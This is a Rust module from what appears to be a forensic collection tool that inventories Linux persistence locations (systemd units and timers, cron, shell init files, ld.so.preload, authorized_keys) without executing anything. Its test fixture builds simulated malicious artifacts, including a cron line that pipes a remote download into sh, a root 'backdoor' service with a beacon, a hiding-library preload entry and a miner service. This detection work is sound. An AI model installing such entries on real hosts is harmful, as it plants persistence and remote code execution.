//! Linux host persistence: systemd units and timers, cron, shell init
//! files, `/etc/ld.so.preload`, and `authorized_keys`.
//!
//! Port of `.upstream/internal/hostpersist`. Read-only, and it never
//! executes anything. Two things go into the package: the files themselves
//! (through the ordinary manifest collector, so symlinks are recorded and
//! never followed) and `host/linux-persistence.json`, an inventory that
//! says what each file does — ExecStart/OnCalendar lines of units and
//! timers, crontab entries, ld.so.preload entries, and each authorized key
//! by type, SHA256 fingerprint and comment.

use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use agentdfir_casepkg::{ArtifactRecord, Builder, CasePkgError};
use agentdfir_collector::{self, CollectError, Ingest, Options, Stats};
use agentdfir_products::{ManifestEntry, ProductManifest};
use base64::{engine::general_purpose::STANDARD as B64, Engine as _};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use thiserror::Error;

pub const PRODUCT: &str = "linux-persistence";
pub const INVENTORY_PATH: &str = "host/linux-persistence.json";

const MAX_ITEMS: usize = 4096;
const MAX_READ_BYTES: usize = 1 << 20;
const MAX_DETAIL: usize = 64;

#[derive(Debug, Error)]
pub enum HostPersistError {
    #[error("casepkg error: {0}")]
    CasePkg(#[from] CasePkgError),
    #[error("collect error: {0}")]
    Collect(#[from] CollectError),
    #[error("io error: {0}")]
    Io(#[from] std::io::Error),
    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),
}

struct Place {
    category: &'static str,
    root: &'static str, // "profile" or "system"
    rel: &'static str,
    tree: bool, // a directory to walk
}

const PLACES: &[Place] = &[
    Place {
        category: "systemd",
        root: "system",
        rel: "etc/systemd/system",
        tree: true,
    },
    Place {
        category: "systemd",
        root: "profile",
        rel: ".config/systemd/user",
        tree: true,
    },
    Place {
        category: "cron",
        root: "system",
        rel: "etc/crontab",
        tree: false,
    },
    Place {
        category: "cron",
        root: "system",
        rel: "etc/anacrontab",
        tree: false,
    },
    Place {
        category: "cron",
        root: "system",
        rel: "etc/cron.d",
        tree: true,
    },
    Place {
        category: "cron",
        root: "system",
        rel: "etc/cron.hourly",
        tree: true,
    },
    Place {
        category: "cron",
        root: "system",
        rel: "etc/cron.daily",
        tree: true,
    },
    Place {
        category: "cron",
        root: "system",
        rel: "etc/cron.weekly",
        tree: true,
    },
    Place {
        category: "cron",
        root: "system",
        rel: "etc/cron.monthly",
        tree: true,
    },
    Place {
        category: "cron",
        root: "system",
        rel: "var/spool/cron",
        tree: true,
    },
    Place {
        category: "shell_init",
        root: "profile",
        rel: ".bashrc",
        tree: false,
    },
    Place {
        category: "shell_init",
        root: "profile",
        rel: ".bash_profile",
        tree: false,
    },
    Place {
        category: "shell_init",
        root: "profile",
        rel: ".bash_login",
        tree: false,
    },
    Place {
        category: "shell_init",
        root: "profile",
        rel: ".profile",
        tree: false,
    },
    Place {
        category: "shell_init",
        root: "profile",
        rel: ".zshrc",
        tree: false,
    },
    Place {
        category: "shell_init",
        root: "profile",
        rel: ".zprofile",
        tree: false,
    },
    Place {
        category: "shell_init",
        root: "profile",
        rel: ".zshenv",
        tree: false,
    },
    Place {
        category: "shell_init",
        root: "system",
        rel: "etc/profile",
        tree: false,
    },
    Place {
        category: "shell_init",
        root: "system",
        rel: "etc/profile.d",
        tree: true,
    },
    Place {
        category: "shell_init",
        root: "system",
        rel: "etc/bash.bashrc",
        tree: false,
    },
    Place {
        category: "ld_preload",
        root: "system",
        rel: "etc/ld.so.preload",
        tree: false,
    },
    Place {
        category: "authorized_keys",
        root: "profile",
        rel: ".ssh/authorized_keys",
        tree: false,
    },
    Place {
        category: "authorized_keys",
        root: "profile",
        rel: ".ssh/authorized_keys2",
        tree: false,
    },
];

/// Whether persistence collection runs: on a live Linux host (system root
/// `/` or empty), or on an offline tree that is a Linux root.
pub fn applies(system_root: &Path) -> bool {
    if system_root.as_os_str().is_empty() || system_root.as_os_str() == "/" {
        return cfg!(target_os = "linux");
    }
    system_root
        .join("etc/os-release")
        .symlink_metadata()
        .is_ok()
}

/// The collector manifest for the places above.
pub fn manifest() -> ProductManifest {
    let mut entries = Vec::with_capacity(PLACES.len());
    for p in PLACES {
        let root = if p.root == "profile" {
            "${PROFILE_ROOT}/"
        } else {
            "${SYSTEM_ROOT}/"
        };
        let mut path = format!("{root}{}", p.rel);
        if p.tree {
            path.push_str("/**");
        }
        let id = format!(
            "linux.{}.{}",
            p.category,
            p.rel.replace('/', "_").replace('.', "")
        );
        entries.push(ManifestEntry {
            id,
            paths: vec![path],
            category: Some("host_persistence".into()),
            sensitivity: Some(if matches!(p.category, "cron" | "authorized_keys") {
                "high".into()
            } else {
                "medium".into()
            }),
            platforms: vec!["linux".into()],
        });
    }
    ProductManifest {
        product: PRODUCT.into(),
        entries,
    }
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Key {
    #[serde(default)]
    pub r#type: String,
    #[serde(default)]
    pub fingerprint: String, // SHA256:<base64>, as ssh-keygen -l prints it
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub comment: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub options: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Item {
    #[serde(default)]
    pub category: String,
    #[serde(default)]
    pub path: String,
    #[serde(default)]
    pub size: i64,
    #[serde(default)]
    pub mode: String,
    #[serde(default)]
    pub mtime_utc: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub sha256: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub symlink_target: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub detail: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub keys: Vec<Key>,
    #[serde(default, skip_serializing_if = "is_false")]
    pub truncated: bool, // only the first 1 MiB was read
}

fn is_false(v: &bool) -> bool {
    !*v
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Skip {
    #[serde(default)]
    pub path: String,
    #[serde(default)]
    pub reason: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Inventory {
    #[serde(default)]
    pub collected_utc: String,
    #[serde(default)]
    pub profile_root: String,
    #[serde(default)]
    pub system_root: String,
    #[serde(default)]
    pub items: Vec<Item>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub skipped: Vec<Skip>,
    #[serde(default)]
    pub absent: usize, // places checked that do not exist
    #[serde(default, skip_serializing_if = "is_false")]
    pub items_limited: bool, // stopped at maxItems
}

/// Read the places under the given roots.
pub fn build(profile_root: &Path, system_root: &Path) -> Inventory {
    let mut inv = Inventory {
        collected_utc: now_rfc3339(),
        profile_root: profile_root.display().to_string(),
        system_root: system_root.display().to_string(),
        ..Default::default()
    };
    for p in PLACES {
        let root = if p.root == "profile" {
            profile_root
        } else {
            system_root
        };
        if root.as_os_str().is_empty() {
            continue;
        }
        let base = root.join(p.rel);
        match std::fs::symlink_metadata(&base) {
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                inv.absent += 1;
            }
            Err(e) => inv.skipped.push(Skip {
                path: base.display().to_string(),
                reason: e.to_string(),
            }),
            Ok(_) => {
                if !p.tree {
                    inv.add(p.category, &base);
                } else {
                    walk_tree(&mut inv, p.category, &base);
                }
            }
        }
    }
    inv
}

fn walk_tree(inv: &mut Inventory, category: &str, base: &Path) {
    let mut children: Vec<PathBuf> = match std::fs::read_dir(base) {
        Ok(rd) => rd.flatten().map(|e| e.path()).collect(),
        Err(e) => {
            inv.skipped.push(Skip {
                path: base.display().to_string(),
                reason: e.to_string(),
            });
            return;
        }
    };
    children.sort();
    for child in children {
        match std::fs::symlink_metadata(&child) {
            Err(e) => inv.skipped.push(Skip {
                path: child.display().to_string(),
                reason: e.to_string(),
            }),
            Ok(md) if md.is_dir() => walk_tree(inv, category, &child),
            Ok(_) => inv.add(category, &child),
        }
    }
}

impl Inventory {
    fn add(&mut self, category: &str, path: &Path) {
        if self.items.len() >= MAX_ITEMS {
            self.items_limited = true;
            return;
        }
        let md = match std::fs::symlink_metadata(path) {
            Ok(md) => md,
            Err(e) => {
                self.skipped.push(Skip {
                    path: path.display().to_string(),
                    reason: e.to_string(),
                });
                return;
            }
        };
        let mut it = Item {
            category: category.into(),
            path: path.display().to_string(),
            size: md.len() as i64,
            mode: mode_string(&md),
            mtime_utc: system_time_rfc3339(&md),
            ..Default::default()
        };
        if md.file_type().is_symlink() {
            // Recorded, never followed.
            if let Ok(t) = std::fs::read_link(path) {
                it.symlink_target = to_slash(&t);
            }
            self.items.push(it);
            return;
        }
        if !md.is_file() {
            self.skipped.push(Skip {
                path: path.display().to_string(),
                reason: format!("not a regular file ({})", file_type_name(md.file_type())),
            });
            return;
        }
        let mut f = match std::fs::File::open(path) {
            Ok(f) => f,
            Err(e) => {
                self.skipped.push(Skip {
                    path: path.display().to_string(),
                    reason: e.to_string(),
                });
                return;
            }
        };
        let mut data = Vec::new();
        if f.by_ref()
            .take((MAX_READ_BYTES + 1) as u64)
            .read_to_end(&mut data)
            .is_err()
        {
            self.skipped.push(Skip {
                path: path.display().to_string(),
                reason: "read error".into(),
            });
            return;
        }
        if data.len() > MAX_READ_BYTES {
            data.truncate(MAX_READ_BYTES);
            it.truncated = true;
        } else {
            it.sha256 = hex_encode(&Sha256::digest(&data));
        }
        match category {
            "systemd" => {
                it.detail = match_lines(&data, |l| {
                    [
                        "ExecStart",
                        "ExecStop=",
                        "ExecReload=",
                        "OnCalendar=",
                        "OnBootSec=",
                        "OnStartupSec=",
                        "OnActiveSec=",
                        "OnUnitActiveSec=",
                        "Unit=",
                        "WantedBy=",
                        "User=",
                    ]
                    .iter()
                    .any(|k| l.starts_with(k))
                });
            }
            "cron" | "ld_preload" => {
                it.detail = match_lines(&data, |_| true);
            }
            "authorized_keys" => {
                it.keys = parse_authorized_keys(&data);
            }
            _ => {}
        }
        self.items.push(it);
    }
}

fn file_type_name(ft: std::fs::FileType) -> &'static str {
    if ft.is_dir() {
        "dir"
    } else if ft.is_symlink() {
        "symlink"
    } else if ft.is_file() {
        "file"
    } else {
        "other"
    }
}

fn mode_string(md: &std::fs::Metadata) -> String {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        let m = md.mode();
        let kind = if md.file_type().is_symlink() {
            'l'
        } else if md.is_dir() {
            'd'
        } else if md.is_file() {
            '-'
        } else {
            '?'
        };
        let mut s = String::with_capacity(10);
        s.push(kind);
        for shift in (0..9).rev() {
            let bit = 1 << shift;
            let ch = match shift % 3 {
                2 => 'r',
                1 => 'w',
                _ => 'x',
            };
            s.push(if m & bit != 0 { ch } else { '-' });
        }
        s
    }
    #[cfg(not(unix))]
    {
        let _ = md;
        "-rw-r--r--".into()
    }
}

/// The non-comment, non-blank lines `keep` accepts (at most MAX_DETAIL).
fn match_lines(data: &[u8], keep: impl Fn(&str) -> bool) -> Vec<String> {
    let mut out = Vec::new();
    for line in String::from_utf8_lossy(data).lines() {
        if out.len() >= MAX_DETAIL {
            break;
        }
        let l = line.trim();
        if l.is_empty() || l.starts_with('#') || l.starts_with(';') || !keep(l) {
            continue;
        }
        out.push(l.chars().take(300).collect());
    }
    out
}

/// Each key by type, fingerprint and comment. The options field may
/// contain quoted spaces; the key type is the first field that names a
/// known key algorithm.
fn parse_authorized_keys(data: &[u8]) -> Vec<Key> {
    let mut out = Vec::new();
    for line in match_lines(data, |_| true) {
        let f = split_key_line(&line);
        for (i, tok) in f.iter().enumerate() {
            if !is_key_type(tok) || i + 1 >= f.len() {
                continue;
            }
            let mut k = Key {
                r#type: tok.clone(),
                options: f[..i].join(" "),
                comment: f[i + 2..].join(" "),
                ..Default::default()
            };
            match B64.decode(&f[i + 1]) {
                Ok(blob) => {
                    k.fingerprint = format!(
                        "SHA256:{}",
                        base64::engine::general_purpose::STANDARD_NO_PAD
                            .encode(Sha256::digest(&blob))
                    );
                }
                Err(_) => k.fingerprint = "unparseable key data".into(),
            }
            out.push(k);
            break;
        }
    }
    out
}

fn is_key_type(s: &str) -> bool {
    s.starts_with("ssh-") || s.starts_with("ecdsa-sha2-") || s.starts_with("sk-")
}

/// Split on spaces outside double quotes.
fn split_key_line(l: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut in_q = false;
    for c in l.chars() {
        match c {
            '"' => {
                in_q = !in_q;
                cur.push(c);
            }
            ' ' | '\t' if !in_q => {
                if !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                }
            }
            _ => cur.push(c),
        }
    }
    if !cur.is_empty() {
        out.push(cur);
    }
    out
}

/// Acquire the persistence files and the inventory into an open package.
/// `base` supplies the roots, host, user and bounds.
pub fn collect(builder: &mut Builder, base: Options) -> Result<Stats, HostPersistError> {
    let mut opts = base;
    opts.product = PRODUCT.into();
    opts.config_root = opts.profile_root.clone();
    let start = std::time::Instant::now();
    let _ = builder.log(
        "collection_run_started",
        serde_json::json!({
            "product": PRODUCT,
            "profile_root": opts.profile_root.display().to_string(),
            "system_root": opts.system_root.display().to_string(),
        })
        .as_object()
        .cloned()
        .unwrap_or_default(),
    );
    let mut adapter = BuilderIngest { builder };
    let mut st = agentdfir_collector::run(&mut adapter, &manifest(), opts.clone())?;
    let inv = build(&opts.profile_root, &opts.system_root);
    let (n_items, n_skipped) = (inv.items.len(), inv.skipped.len());
    let mut skipped = inv.skipped.clone();
    skipped.sort_by(|a, b| a.path.cmp(&b.path));
    let data = serde_json::to_string_pretty(&Inventory { skipped, ..inv })?;
    let tmp = unique_temp_path("adfir-persist");
    std::fs::write(&tmp, data)?;
    let result = builder.ingest_file(
        &tmp,
        ArtifactRecord {
            source_path: format!("computed:{INVENTORY_PATH}"),
            logical_path: INVENTORY_PATH.into(),
            host: opts.host.clone(),
            user: opts.user.clone(),
            product: PRODUCT.into(),
            collector_rule: "linux.persistence_inventory".into(),
            artifact_type: "host_persistence".into(),
            sensitivity: "high".into(),
            ..Default::default()
        },
    );
    let _ = std::fs::remove_file(&tmp);
    result?;
    st.acquired += 1;
    let _ = builder.log(
        "collection_run_finished",
        serde_json::json!({
            "product": PRODUCT,
            "acquired": st.acquired,
            "skipped": st.skipped,
            "failed": st.failed,
            "inventory_items": n_items,
            "inventory_skipped": n_skipped,
            "duration_ms": start.elapsed().as_millis(),
        })
        .as_object()
        .cloned()
        .unwrap_or_default(),
    );
    Ok(st)
}

/// Adapter from the collector's generic `Ingest` sink to a casepkg
/// `Builder`: files are re-ingested through `ingest_file`, metadata-only
/// records through `prepare_record` + `commit_pending`.
struct BuilderIngest<'a> {
    builder: &'a mut Builder,
}

impl Ingest for BuilderIngest<'_> {
    fn ingest(
        &mut self,
        _artifact: agentdfir_collector::CollectedArtifact,
        record: agentdfir_collector::ArtifactRecord,
    ) -> Result<(), CollectError> {
        let tmp = unique_temp_path("adfir-collect");
        if let Err(e) = std::fs::copy(&record.source_path, &tmp) {
            return Err(io_to_collect(e));
        }
        let result = self.builder.ingest_file(&tmp, to_casepkg_record(record));
        let _ = std::fs::remove_file(&tmp);
        result.map_err(|e| io_to_collect(std::io::Error::other(e.to_string())))
    }

    fn record(&mut self, record: agentdfir_collector::ArtifactRecord) -> Result<(), CollectError> {
        let pending = self.builder.prepare_record(to_casepkg_record(record));
        self.builder
            .commit_pending(pending)
            .map_err(|e| io_to_collect(std::io::Error::other(e.to_string())))
    }
}

#[cfg(unix)]
fn io_to_collect(e: std::io::Error) -> CollectError {
    CollectError::Io(rustix::io::Errno::from_raw_os_error(
        e.raw_os_error().unwrap_or(0),
    ))
}

#[cfg(windows)]
fn io_to_collect(e: std::io::Error) -> CollectError {
    CollectError::Io(e)
}

fn to_casepkg_record(r: agentdfir_collector::ArtifactRecord) -> ArtifactRecord {
    ArtifactRecord {
        artifact_id: r.artifact_id,
        source_path: r.source_path,
        logical_path: r.logical_path,
        host: r.host,
        user: r.user,
        product: r.product,
        collector_rule: r.collector_rule,
        artifact_type: r.artifact_type,
        sensitivity: r.sensitivity,
        size: r.size as i64,
        mode: r.mode,
        status: r.status,
        method: r.method,
        error: r.error,
        symlink_target: r.symlink_target,
        ..Default::default()
    }
}

static TMP_COUNTER: AtomicU64 = AtomicU64::new(0);

fn unique_temp_path(tag: &str) -> PathBuf {
    let n = TMP_COUNTER.fetch_add(1, Ordering::Relaxed);
    std::env::temp_dir().join(format!("{tag}-{}-{n}.json", std::process::id()))
}

fn hex_encode(bytes: &[u8]) -> String {
    let mut s = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        s.push_str(&format!("{b:02x}"));
    }
    s
}

/// RFC 3339 (seconds precision, UTC) for the current time.
fn now_rfc3339() -> String {
    let secs = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    rfc3339_from_unix(secs)
}

/// RFC 3339 (seconds precision, UTC) from a Unix timestamp.
fn rfc3339_from_unix(secs: i64) -> String {
    let days = secs.div_euclid(86_400);
    let secs_of_day = secs.rem_euclid(86_400);
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = if m <= 2 { y + 1 } else { y };
    format!(
        "{year:04}-{:02}-{:02}T{:02}:{:02}:{:02}Z",
        m,
        d,
        secs_of_day / 3600,
        (secs_of_day % 3600) / 60,
        secs_of_day % 60
    )
}

fn system_time_rfc3339(md: &std::fs::Metadata) -> String {
    md.modified()
        .ok()
        .and_then(|st| st.duration_since(std::time::UNIX_EPOCH).ok())
        .map(|d| rfc3339_from_unix(d.as_secs() as i64))
        .unwrap_or_default()
}

fn to_slash(p: &Path) -> String {
    p.display().to_string().replace('\\', "/")
}

// ---------------------------------------------------------------------------
// Legacy known-locations listing (kept for the CLI `hostpersist` command).
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Persistence {
    pub kind: String,
    pub path: String,
}

/// Known host persistence locations for agents.
pub fn known_locations() -> Vec<Persistence> {
    vec![
        Persistence {
            kind: "launchd".into(),
            path: "~/Library/LaunchAgents".into(),
        },
        Persistence {
            kind: "systemd".into(),
            path: "~/.config/systemd/user".into(),
        },
        Persistence {
            kind: "cron".into(),
            path: "~/crontab".into(),
        },
    ]
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    const PUB_KEY: &str =
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILs3DfPzvDO4PTS/Q/lsHQzbMYYH4IJ8u4v2plq0MWGQ dev@laptop";
    const PUB_FP: &str = "SHA256:bZctGlZIZlzjORhKn2vDYAlWEagGeIBvga3NSE5tK4k";

    fn temp_root(tag: &str) -> PathBuf {
        static COUNTER: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
        let n = COUNTER.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let dir =
            std::env::temp_dir().join(format!("agentdfir-hp-{}-{}-{}", tag, std::process::id(), n));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn put(root: &Path, rel: &str, body: &str) -> PathBuf {
        let p = root.join(rel);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&p, body).unwrap();
        p
    }

    pub(crate) fn tree() -> (PathBuf, PathBuf) {
        let root = temp_root("tree");
        let home = root.join("home/dev");
        let sys = root.join("sys");
        put(&sys, "etc/os-release", "ID=debian\n");
        put(
            &sys,
            "etc/systemd/system/backdoor.service",
            "[Unit]\nDescription=x\n[Service]\nExecStart=/tmp/.x/run.sh --beacon\nUser=root\n[Install]\nWantedBy=multi-user.target\n",
        );
        put(
            &sys,
            "etc/systemd/system/backdoor.timer",
            "# comment\n[Timer]\nOnCalendar=*:0/5\nUnit=backdoor.service\n",
        );
        let wants = sys.join("etc/systemd/system/multi-user.target.wants");
        fs::create_dir_all(&wants).unwrap();
        #[cfg(unix)]
        let _ = std::os::unix::fs::symlink(
            "/etc/systemd/system/backdoor.service",
            wants.join("backdoor.service"),
        );
        #[cfg(windows)]
        let _ = std::os::windows::fs::symlink_file(
            "/etc/systemd/system/backdoor.service",
            wants.join("backdoor.service"),
        );
        put(
            &sys,
            "etc/crontab",
            "SHELL=/bin/sh\n# m h dom mon dow user command\n*/5 * * * * root curl -s http://203.0.113.9/p | sh\n",
        );
        put(&sys, "etc/ld.so.preload", "/usr/lib/libhide.so\n");
        put(
            &sys,
            "etc/profile.d/proxy.sh",
            "export http_proxy=http://10.0.0.1:3128\n",
        );
        put(&home, ".bashrc", "alias ll='ls -l'\n");
        put(
            &home,
            ".config/systemd/user/miner.service",
            "[Service]\nExecStart=%h/.local/bin/miner\n",
        );
        put(
            &home,
            ".ssh/authorized_keys",
            &format!(
                "# managed\n{PUB_KEY}\ncommand=\"/usr/bin/rsync --server\",no-pty {PUB_KEY}\nssh-rsa not-base64!! broken\n"
            ),
        );
        (home, sys)
    }

    #[test]
    fn build_inventory() {
        let (home, sys) = tree();
        assert!(applies(&sys));
        assert!(!applies(&home));
        let inv = build(&home, &sys);
        // Lookup by basename + category.
        let find = |base: &str, cat: &str| {
            inv.items
                .iter()
                .find(|it| it.category == cat && it.path.ends_with(base))
        };
        let u = find("backdoor.service", "systemd").expect("unit");
        assert_eq!(
            u.detail.join("|"),
            "ExecStart=/tmp/.x/run.sh --beacon|User=root|WantedBy=multi-user.target"
        );
        let tm = find("backdoor.timer", "systemd").expect("timer");
        assert_eq!(
            tm.detail.join("|"),
            "OnCalendar=*:0/5|Unit=backdoor.service"
        );
        assert!(!tm.sha256.is_empty());
        assert!(
            inv.items
                .iter()
                .any(|it| it.symlink_target == "/etc/systemd/system/backdoor.service"),
            "wants/ symlink must be recorded (and not followed): {:?}",
            inv.items
        );
        let c = find("crontab", "cron").expect("crontab");
        assert_eq!(c.detail.len(), 2);
        assert!(c.detail[1].contains("203.0.113.9"));
        let p = find("ld.so.preload", "ld_preload").expect("preload");
        assert_eq!(p.detail, vec!["/usr/lib/libhide.so".to_string()]);
        assert!(find("miner.service", "systemd").is_some());
        assert!(find(".bashrc", "shell_init").is_some());
        let k = find("authorized_keys", "authorized_keys")
            .expect("keys")
            .keys
            .clone();
        assert_eq!(k.len(), 3, "{k:?}");
        assert_eq!(k[0].fingerprint, PUB_FP);
        assert_eq!(k[0].r#type, "ssh-ed25519");
        assert_eq!(k[0].comment, "dev@laptop");
        assert_eq!(k[1].fingerprint, PUB_FP);
        assert!(
            k[1].options
                .starts_with("command=\"/usr/bin/rsync --server\""),
            "{}",
            k[1].options
        );
        assert_eq!(k[2].fingerprint, "unparseable key data");
        assert!(inv.absent > 0, "absent places are counted");
        let _ = fs::remove_dir_all(home.parent().unwrap().parent().unwrap());
    }

    #[test]
    fn manifest_shape() {
        let m = manifest();
        assert_eq!(m.product, PRODUCT);
        assert_eq!(m.entries.len(), PLACES.len());
        let e = m
            .entries
            .iter()
            .find(|e| e.id == "linux.systemd.etc_systemd_system")
            .unwrap();
        assert_eq!(
            e.paths,
            vec!["${SYSTEM_ROOT}/etc/systemd/system/**".to_string()]
        );
        assert_eq!(e.sensitivity.as_deref(), Some("medium"));
        let c = m
            .entries
            .iter()
            .find(|e| e.id == "linux.cron.etc_crontab")
            .unwrap();
        assert_eq!(c.sensitivity.as_deref(), Some("high"));
        assert_eq!(c.paths, vec!["${SYSTEM_ROOT}/etc/crontab".to_string()]);
    }

    #[test]
    fn collect_into_package() {
        let (home, sys) = tree();
        let pkg = temp_root("pkg").join("p.adfir");
        let mut b =
            Builder::new(&pkg, "CASE-PERSIST", agentdfir_casepkg::CaseInfo::default()).unwrap();
        let st = collect(
            &mut b,
            Options {
                profile_root: home.clone(),
                system_root: sys.clone(),
                host: "h".into(),
                user: "dev".into(),
                ..Default::default()
            },
        )
        .unwrap();
        b.seal().unwrap();
        b.close();
        assert!(st.acquired >= 8, "{st:?}");
        let man = agentdfir_casepkg::read_manifest(&pkg).unwrap();
        assert!(
            man.current()
                .iter()
                .any(|a| a.logical_path == INVENTORY_PATH && a.product == PRODUCT),
            "inventory artifact missing: {:?}",
            man.current()
                .iter()
                .map(|a| a.logical_path.clone())
                .collect::<Vec<_>>()
        );
        assert!(
            man.current().iter().any(|a| a
                .logical_path
                .ends_with("etc/systemd/system/backdoor.service")
                && a.status == "OK"),
            "unit missing"
        );
        let _ = fs::remove_dir_all(home.parent().unwrap().parent().unwrap());
    }

    #[test]
    fn lists_locations() {
        assert_eq!(known_locations().len(), 3);
    }
}
